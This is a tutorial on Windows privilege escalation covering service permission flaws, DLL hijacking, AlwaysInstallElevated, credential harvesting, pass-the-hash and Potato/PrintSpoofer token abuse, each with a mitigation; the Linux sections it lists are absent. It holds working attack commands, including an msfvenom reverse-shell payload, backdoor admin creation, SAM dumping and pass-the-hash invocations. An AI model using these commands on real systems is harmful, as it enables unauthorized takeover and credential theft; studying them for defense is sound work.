# Windows & Linux Privilege Escalation: Complete Guide

> **Disclaimer:** Use every technique in this guide only in authorized environments: your own lab, CTFs (HackTheBox, TryHackMe, VulnHub), or a penetration test with written permission. Using these techniques on any system without permission is illegal.

## Table of Contents

**Windows Privilege Escalation**
1. Essential Basics
2. Insecure File Permissions
3. Unquoted Service Path
4. Weak Registry Permissions
5. Insecure Service Executables
6. DLL Hijacking
7. AutoRuns
8. AlwaysInstallElevated
9. Registry Password
10. Save Creds
11. Configuration Files
12. SAM Database Creds
13. Pass The Hash Attack
14. Scheduled Tasks
15. Startup Apps
16. Token Impersonation (Potato Attacks & PrintSpoofer)

**Linux Privilege Escalation**
1. Essential Basics
2. Kernel Exploits
3. Service Exploits
4. Weak File Permissions
5. Backup SSH Keys
6. Sudo Misconfiguration
7. Abusing Intended Functionality
8. PATH / LD_PRELOAD / LD_LIBRARY_PATH
9. CronJobs File Permissions
10. Wildcards & Filenames
11. SUID & SGID Shell Escape Sequences

---

# 🪟 Windows Privilege Escalation

## Episode-01: Essential Basics

### Privilege Escalation Strategy

Every PrivEsc case follows the same logic: **enumerate → find a misconfiguration → exploit it → verify**.

```mermaid
flowchart TD
    A[Low-Priv Shell Obtained] --> B[System Enumeration]
    B --> C{Misconfiguration Found?}
    C -- No --> B
    C -- Yes --> D[Choose the Right Technique]
    D --> E[Exploit]
    E --> F{SYSTEM/Admin Access?}
    F -- No --> B
    F -- Yes --> G[Collect Loot + Proof]
```

**Enumeration checklist:**

| Step | Command | What to look for |
|---|---|---|
| OS/build info | `systeminfo` | Patch level, architecture |
| User/privileges | `whoami /all` | Groups, SID, current privileges |
| User list | `net user`, `net localgroup administrators` | Other accounts |
| Processes/services | `tasklist /svc`, `netstat -ano` | What is running, under which account |
| Scheduled tasks | `schtasks /query /fo LIST /v` | Who runs them, from which path |
| Patch history | `wmic qfe list` | Missing hotfixes (kernel exploits) |
| File permissions | `icacls`, `accesschk.exe` | Writable binaries/registry keys |

### Windows User Account, Service Account, Groups, Resources, ACLs & ACEs

- **User Account:** A regular logon user (local or domain).
- **Service Account:** The identity a service runs under, such as `SYSTEM`, `LOCAL SERVICE`, `NETWORK SERVICE`, or IIS's `IIS APPPOOL\...`. These have their own privilege sets, often including `SeImpersonatePrivilege`.
- **Groups:** Collections of users (`Administrators`, `Users`, `Remote Desktop Users`). Group membership makes access control easier to manage.
- **Resource:** Any securable object: a file, registry key, service, printer, and so on.
- **ACL (Access Control List):** The permission list attached to a resource. There are two kinds: the **DACL** (controls who can access the object) and the **SACL** (used for auditing).
- **ACE (Access Control Entry):** One entry in an ACL. It states who (SID), which permission (Read/Write/FullControl), and whether it is Allow or Deny.

→ Core idea of PrivEsc: if a resource's ACL is weakly configured (for example `Everyone: FullControl`) and a high-privilege process uses that resource, that is your escalation path.

### Important Privileges

| Privilege | What it allows | How it is abused |
|---|---|---|
| `SeImpersonatePrivilege` | Impersonating the token of an authenticated client | Hijacking a SYSTEM token with the Potato family (RottenPotato, JuicyPotato, PrintSpoofer, GodPotato) |
| `SeAssignPrimaryTokenPrivilege` | Assigning a primary token to another process | Combined with impersonation, spawning a SYSTEM process directly |
| `SeRestorePrivilege` | Overwriting any file, ignoring ACLs | Replacing service binaries/DLLs to run SYSTEM code |
| `SeTakeOwnershipPrivilege` | Becoming the owner of any object | Taking ownership, granting yourself FullControl, then modifying the object |

Check with: `whoami /priv`. If any of the above shows as `Enabled`, that is your escalation vector.

### Privilege Escalation Tools

| Tool | Type | Purpose |
|---|---|---|
| **winPEAS** | EXE/BAT | Automated scan for all kinds of misconfigurations |
| **Seatbelt** | C# | Situational awareness and security configuration checks |
| **PowerUp** | PowerShell (PowerSploit) | Automated checks for common PrivEsc vectors (`Invoke-AllChecks`) |
| **SharpUp** | C# | C# version of PowerUp |
| **Watson** | C# | Suggests kernel exploits based on missing patches |
| **accesschk.exe** | Sysinternals | Viewing ACLs on files, registry keys, and services |
| **PrivescCheck** | PowerShell | Detailed audit report |

---

## Episode-02: Insecure File Permissions

**Concept:** A service runs with SYSTEM/Admin privileges, but you have write access to its executable or script file (or to its folder). Replacing the file and restarting the service makes your code run as SYSTEM.

**Finding it:**
```cmd
icacls "C:\Program Files\VulnService\service.exe"
accesschk64.exe -accepteula -quvw "C:\Program Files\VulnService"
```
If you see `(F)`, `(M)`, or `Users:(W)`, you have write permission.

**Exploit:** Replace the original file with a malicious binary (for example, an exe that runs `net user hacker Pass123! /add && net localgroup administrators hacker /add`), then:
```cmd
sc stop VulnService & sc start VulnService
```

**Mitigation:** Grant write access on service binary folders only to Admin/SYSTEM.

---

## Episode-03: Unquoted Service Path

**Concept:** If a service path contains spaces and is not enclosed in quotes (`"..."`), Windows splits the path at each space and tries each piece as an executable, starting from the root.

Example: `C:\Program Files\Some Service\service.exe` without quotes makes Windows try these in order:
```
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Service\service.exe
```

**Finding it:**
```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """
```

**Exploit:** If you have write access to `C:\Program Files\` or any earlier segment of the path, place a malicious exe with the matching name (`Program.exe`) there and restart the service.

**Mitigation:** Quote all service paths (`"C:\Program Files\...\service.exe"`).

---

## Episode-04: Weak Registry Permissions

**Concept:** Each service's configuration lives under `HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>`. If you have write access to that registry key, you can change the `ImagePath` value to point at your own binary.

**Finding it:**
```cmd
accesschk64.exe -kvuqs Users hklm\system\currentcontrolset\services
```

**Exploit:**
```cmd
reg add "HKLM\SYSTEM\CurrentControlSet\Services\VulnSvc" /v ImagePath /t REG_EXPAND_SZ /d "C:\Users\Public\evil.exe" /f
sc stop VulnSvc & sc start VulnSvc
```

**Mitigation:** Grant write permission on service registry keys only to Admin.

---

## Episode-05: Insecure Service Executables

This is similar to Episode-02, but the focus is **the ACL on the executable file itself**, not the folder. The folder may be protected while the executable has its own weak permission.

**Finding it:**
```cmd
icacls "C:\Windows\VulnService\service.exe"
```
If you see `BUILTIN\Users:(F)` or `(M)`, you can overwrite that file directly without placing a new file in the folder.

**Exploit:** Replace the file directly with a malicious payload, then restart the service.

**Mitigation:** Verify explicit ACLs on executable files instead of relying on inherited permissions.

---

## Episode-06: DLL Hijacking

**Concept:** If an application loads a DLL by name only (without a full path), and a writable folder appears earlier in the Windows search order, placing a malicious DLL with the same name in that folder causes it to be loaded instead.

**Default DLL Search Order (when SafeDllSearchMode is on):**

```
Folder the application was loaded from
   → System32
      → 16-bit System folder
         → Windows directory
            → Current directory
               → Folders listed in PATH
```

**Finding it:** Use Sysinternals **Procmon** with filters `Result = NAME NOT FOUND` and `Path ends with .dll` to see which DLLs are missing. Alternatively, use PowerUp's `Find-PathDLLHijack`.

**Exploit:** Compile a malicious DLL with a `DllMain` that runs your payload, place it under the missing name in the writable path, then restart the application or service.

**Mitigation:** Always load DLLs using a full path; keep SafeDllSearchMode enabled.

---

## Episode-07: AutoRuns

**Concept:** Programs that start automatically at logon or boot: `Run`/`RunOnce` registry keys, the Startup folder, and auto-start services. If these run as SYSTEM/Admin and their target file or path is writable, your code will run with that privilege at the next boot or logon.

**Finding it:**
```cmd
autorunsc64.exe -a * -ct -accepteula
```
Check the permissions of each entry's target file with `icacls`.

**Exploit:** If you find a writable target, replace it with malicious code and wait for a reboot or logon.

**Mitigation:** Keep ACLs on autorun targets strict.

---

## Episode-08: AlwaysInstallElevated

**Concept:** If both registry values (in HKLM and HKCU) are set to `AlwaysInstallElevated = 1`, any user can install a `.msi` package with SYSTEM privileges, without any permission check.

**Checking:**
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
Vulnerable if both return `1`.

**Exploit:**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o evil.msi
```
```cmd
msiexec /quiet /qn /i evil.msi
```

**Mitigation:** Keep this policy disabled (it is disabled by default).

---

## Episode-09: Registry Password

**Concept:** Some applications and settings store plaintext or weakly encoded passwords in the registry. Examples include Windows Autologon, some VNC servers, and older software.

**Checking:**
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKCU\Software\ORL\WinVNC3\Password"
```

VNC passwords are encoded with a fixed, publicly known key, so they are easy to decrypt.

**Mitigation:** Never store plaintext credentials in the registry.

---

## Episode-10: Save Creds

**Concept:** Credentials saved in Windows Credential Manager can be reused without knowing the plaintext password.

**Finding it:**
```cmd
cmdkey /list
```

**Exploit:** If saved credentials for an admin user appear:
```cmd
runas /savecred /user:ADMIN cmd.exe
```
A cmd window opens as that user without asking for a password.

**Mitigation:** Avoid using `runas /savecred`; when finished, clear saved entries with `cmdkey /delete:<target>`.

---

## Episode-11: Configuration Files

**Concept:** Various configuration files often contain plaintext credentials:

| File | Possible information |
|---|---|
| `C:\Windows\Panther\Unattend.xml` | Local admin password set during OS deployment (Base64) |
| `web.config` / `applicationHost.config` | Database connection strings |
| `Groups.xml` (SYSVOL, GPP) | `cpassword`, encrypted with a publicly published Microsoft AES key, so trivially decryptable |
| Application config files (`.ini`, `.cfg`, `.xml`) | Hardcoded credentials |

**Finding it:**
```cmd
findstr /si password *.xml *.ini *.txt *.config
```

**Mitigation:** Delete sensitive files after provisioning; avoid plaintext credential storage.

---

## Episode-12: SAM Database Creds

**Concept:** Password hashes for local users in the SAM (Security Account Manager) hive are encrypted with the boot key stored in the SYSTEM hive. If you have both hives, you can extract the hashes offline.

**Extracting (requires Admin or SeBackupPrivilege):**
```cmd
reg save hklm\sam sam.hive
reg save hklm\system system.hive
```

**Offline dump:**
```bash
secretsdump.py -sam sam.hive -system system.hive LOCAL
```
Then crack with `hashcat -m 1000`.

**Mitigation:** Protect backup files; restrict `SeBackupPrivilege`.

---

## Episode-13: Pass The Hash Attack

**Concept:** NTLM authentication does not require the plaintext password; the hash alone is enough to authenticate. If you obtain the NTLM hash of a privileged user somehow (Mimikatz, SAM dump, LSASS dump), you can log in as that user on other machines too.

**Examples:**
```bash
# Mimikatz
sekurlsa::pth /user:Administrator /domain:. /ntlm:<HASH> /run:cmd.exe

# Impacket
psexec.py -hashes :<NTLM_HASH> administrator@<TARGET_IP>

# CrackMapExec
crackmapexec smb <TARGET_RANGE> -u administrator -H <HASH>
```

**Mitigation:** Enable Credential Guard, keep local admin passwords unique with LAPS, and disable NTLM where possible.

---

## Episode-14: Scheduled Tasks

**Concept:** If a scheduled task running with high privileges has a target script or binary that is writable, you can modify that file so your code runs when the task triggers.

**Finding it:**
```cmd
schtasks /query /fo LIST /v | more
icacls "C:\Scripts\backup.ps1"
```

**Exploit:** Add a payload to the writable script, then wait for the scheduled time (or, if you have permission, run `schtasks /run /tn "TaskName"`).

**Mitigation:** Keep strict ACLs on scheduled task scripts and binaries.

---

## Episode-15: Startup Apps

**Concept:** Anything placed in the shared Startup folder (`C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp`) runs whenever any user logs on. If this folder is writable, your payload will run with an admin's privileges when an admin logs on interactively.

**Finding it:**
```cmd
icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
```

**Exploit:** If writable, place a `.exe` or `.bat` payload there and wait for the next admin logon.

**Mitigation:** Block write access to this folder for regular users.

---

## Episode-16: Token Impersonation: Potato Attacks & PrintSpoofer

**Concept:** `SeImpersonatePrivilege` is common (for example on IIS `APPPOOL` or MSSQL service accounts), but you cannot directly spawn a SYSTEM process without `SeAssignPrimaryTokenPrivilege`. **Potato-family** tools trick a SYSTEM service into authenticating to a listener you control (using NTLM relay or local RPC techniques), so you can capture the SYSTEM token.

| Tool | Technique | Notes |
|---|---|---|
| RottenPotato | BITS/COM abuse | Old, mostly patched |
| JuicyPotato | Uses specific COM CLSIDs | Patched on Server 2019+/Win10 1809+ |
| **PrintSpoofer** | Print Spooler named pipe abuse | Works when the Spooler service is running |
| RoguePotato | NTLM relay via a fake OXID resolver | Useful when JuicyPotato does not work |
| GodPotato | Broad compatibility bypass | Wide support including Server 2019/2022 |

**Usage:**
```cmd
whoami /priv
:: If SeImpersonatePrivilege = Enabled →
PrintSpoofer.exe -i -c cmd
```

**Mitigation:** Do not grant unnecessary `SeImpersonatePrivilege` to service accounts, keep the Print Spooler disabled when not needed, and keep patches up to date.

---

---

## Resources for Practice

- **TryHackMe**: Windows/Linux PrivEsc rooms
- **HackTheBox**: Starting Point and retired boxes
- **GTFOBins**: gtfobins.github.io
- **LOLBAS**: lolbas-project.github.io (the Windows equivalent of GTFOBins)
- **PayloadsAllTheThings**: GitHub repository with PrivEsc checklists and scripts
